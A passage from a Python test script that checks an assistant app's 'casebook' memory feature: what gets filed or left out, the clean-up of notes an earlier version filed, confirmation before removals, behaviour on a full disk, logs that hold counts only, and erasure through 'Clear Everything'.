for no_ in ("no", "ok, but not bamboo", "ok, granite then", "ok?", "tell me more"):
    check(settles([("and the pond?", OFFER), (no_, "ok")], {"bamboo screens": ("decided", OFFER)}) == [], f"without a plain yes it is not: {no_}")
check(settles([("could the attic hold a bath?", "ok"), ("paint the attic white", "ok")], {"hold a bath": ("fact", "could the attic hold a bath?"), "paint the": ("asked", "paint the attic white")}) == [],
      "a question and a request are not")
old_ = Phone()
old_.say("get the Nova voice", (FETCH,), **ON)
old_.say("and", **ON)
quiet(old_, lines_of({"Nova voice is": ("fact", FETCH)}))
next(y for y in old_.record().lines if y["text"].startswith(FETCH))["book"] = {"name": "Voices", "about": "voices", "replaces": 0, "at": "2026-12-25"}
old_.say("then", **ON)
check(current("default", "Voices") is None and "waits" not in marks(old_), "one chosen before this check is dropped, not filed")
n = book_of("default")["change"]
do(old_, "remember that the skylight is triple glazed", cb("save", name="Skylight", about="the skylight", text="the skylight is triple glazed"), **ON)
check(current("default", "Skylight") == ["the skylight is triple glazed"] and book_of("default")["change"] == n + 1, "what he asks to be remembered is saved at once")

# ---- the clean-up, once for each casebook from before
def as_before():
    """The casebook as an earlier version left it."""
    text_, held_, _ = bm.RECORDS.read_book(KEY["default"], "default")
    b_ = json.loads(text_)
    b_.pop("tidied", None)
    bm.RECORDS.put_book(KEY["default"], b_, held_)


def filed_before(his, its_, entry, kind="fact"):
    """A chat in which the earlier version filed the assistant's own words by itself."""
    c_, real_ = Phone(), bm.Records.settled
    c_.say(his, (its_,), **ON)
    c_.say("and", **ON)
    bm.Records.settled = lambda self_, rec_, x_: x_["text"].startswith((its_, his))
    try:
        quiet(c_, Filer(lambda new, text: "\n".join(f"{n_} | {entry} | about {entry} | -" for n_ in new), kind))
        c_.say("then", **ON)
    finally:
        bm.Records.settled = real_
    return c_


check(book_of("default").get("tidied") is True, "a casebook begun by this version needs no clean-up")
old_ = filed_before("The cellar door is painted red", "I will read the cellar tests next", "Cellar")
check(len(current("default", "Cellar")) == 2, f"filed by the earlier version: {current('default', 'Cellar')}")
do(old_, "x", cb("save", name="Cellar", text="The assistant noted a cellar shelf"), **ON)
do(old_, "remember that the attic hatch squeaks", cb("save", name="Hatch", about="the attic hatch", text="the attic hatch squeaks"), **ON)
as_before()
restart()
kept_ = {y["l"] for e_ in book_of("default")["entries"].values() for y in e_["lines"]}
new_ = Phone()
new_.say("hello", **ON)
now_ = {y["l"] for e_ in book_of("default")["entries"].values() for y in e_["lines"]}
n = book_of("default")["change"] - 1
check(current("default", "Cellar") == ["The cellar door is painted red", "The assistant noted a cellar shelf"] and len(kept_ - now_) == 1,
      f"only the working note goes; his words and what the tool saved stay: {current('default', 'Cellar')}")
check(new_.answer == f"ok\n\n**Casebook {n}:** removed 1 working note from Cellar" and bm.bare(new_.answer) == "ok", f"said once: {new_.answer!r}")
check(current("default", "Hatch") == ["the attic hatch squeaks"], "what he asked for stays")
new_.say("again", **ON)
check("**Casebook" not in new_.answer, "not a second time")
check(do(new_, f"undo {n}", cb("undo", change=n), **ON).startswith("Undone") and len(current("default", "Cellar")) == 3, "it can be undone")
new_.say("and now", **ON)
check(len(current("default", "Cellar")) == 3 and "**Casebook" not in new_.answer, "and stays undone")
as_before()
new_.say("clean", **ON)
check(len(current("default", "Cellar")) == 2, "(gone again)")
as_before()
new_.say("nothing left", **ON)
check(new_.answer == "ok" and book_of("default")["tidied"] is True, "nothing to remove: nothing is said, and it is done")
filed_before("What about the loft", "I will look at the loft files first", "Loft")
as_before()
new_.say("stopped", **ON)
check(current("default", "Loft") == ["What about the loft"], "an entry keeps what rests on his words")

# ---- he asks for a removal in a chat that has read the web
rm = Phone()
do(rm, "remember that the Sky voice is slow", cb("save", name="Voices", about="stock voices", text="the Sky voice is slow"), **ON)
do(rm, "remember that the Oak voice is deep", cb("save", name="Voices", text="the Oak voice is deep"), **ON)
do(rm, "look it up", WEB, **ON)
sky, oak = (y["l"] for y in bm._find(book_of("default"), "Voices")[1]["lines"])
for t_ in ("tell me more", "don't remove the note about Sky", "should I remove the note about Sky?", "remove the note about Oak", "remove the bad notes"):
    check(do(rm, t_, cb("remove", name="Voices", lines=[sky]), **ON) == bm.BOOK_ASKS and len(current("default", "Voices")) == 2, f"asked first: {t_}")
    rm.say("something else", **ON)                       # (a question that stood is over)
check(do(rm, "remove the note about Sky", cb("remove", name="Voices", lines=[sky]), **ON).startswith("Removed") and current("default", "Voices") == ["the Oak voice is deep"],
      "his own request is carried out at once, for what he named")
check(do(rm, "delete Voices from the casebook", cb("remove", name="Voices"), **ON).startswith("Removed") and current("default", "Voices") is None, "an entry too")

# ---- a plan: in its words, and once
fp = Phone()
for k_ in range(10):
    fp.say(f"Lamp {k_} hangs in the hall", **ON)
fp.say("and", **ON)
quiet(fp, Filer(pick("Lamp", "Lamps", "the lamps")))
fp.say("a lake", ([("make_image", {"prompt": "a lake", "explicit": False})],), keep=False, **ON)
plan = next(f_["v"] for f_ in fp.frames if f_["t"] == "plan")
check(plan["say"].count("**Casebook ") == 3 == len(current("default", "Lamps")) and "**Casebook " not in fp.answer, "in an answer that ends in a picture: in the plan's words, and only there")

# ---- a disk that takes nothing
DISK._write = lambda *a_: (_ for _ in ()).throw(OSError("full"))
fp.say("full", **ON)
del DISK._write
check("**Casebook " not in fp.answer and marks(fp).count("waits") == 7, "a full disk: nothing is claimed, it waits")
check(bm.FILING_SYSTEM in "\n".join(x["text"] for x in fd.instruction_sections()), "the request is on the page")
check(any("casebook: 1 lines filed by itself" in x for x in logged) and not any("Terrace" in x or "steel" in x for x in logged), "the log has counts only")
fd.LLAMA.running, fd.LLAMA.port, fd._model_settings, fd.GPU, fd.LLAMA.key = was_
restart()

# ---- off by the phone's switch, Clear Everything, nothing in the clear
v = Phone()
v.say("x", memory={"auto": False, "notes": []})
check(bm.ASKED_CASEBOOK in v.saw[0][0]["content"] and bm.AUTO_CASEBOOK not in v.saw[0][0]["content"], "saves by itself only with the phone's switch on")
v.say("x", memory=MEMORY)
check(bm.AUTO_CASEBOOK in v.saw[0][0]["content"], "on")
check(all(t["function"]["name"] in "\n".join(x["text"] for x in fd.instruction_sections()) for t in bm.CASEBOOK)
      and any(bm.HOW_CASEBOOK in x["text"] for x in fd.instruction_sections()), "its instructions are on the page")
for f_ in Path(HOME).rglob("*"):
    if f_.is_file() and any(x in f_.read_bytes() for x in (BOOKMARK.encode(), BOOKMARK.encode("utf-16-le"), *KEY.values())):
        check(False, f"in the clear: {f_.name}")
check(not any(BOOKMARK in x or "Deck plan" in x for x in logged), "no word of it in the log")
fd.job_forget({}, frames.append, threading.Event())
check("the casebook" in frames[-1]["erased"] and not MEM.exists(), "Clear Everything takes it")

print(f"{checks} checks, {failed} failed", flush=True)
os._exit(1 if failed else 0)
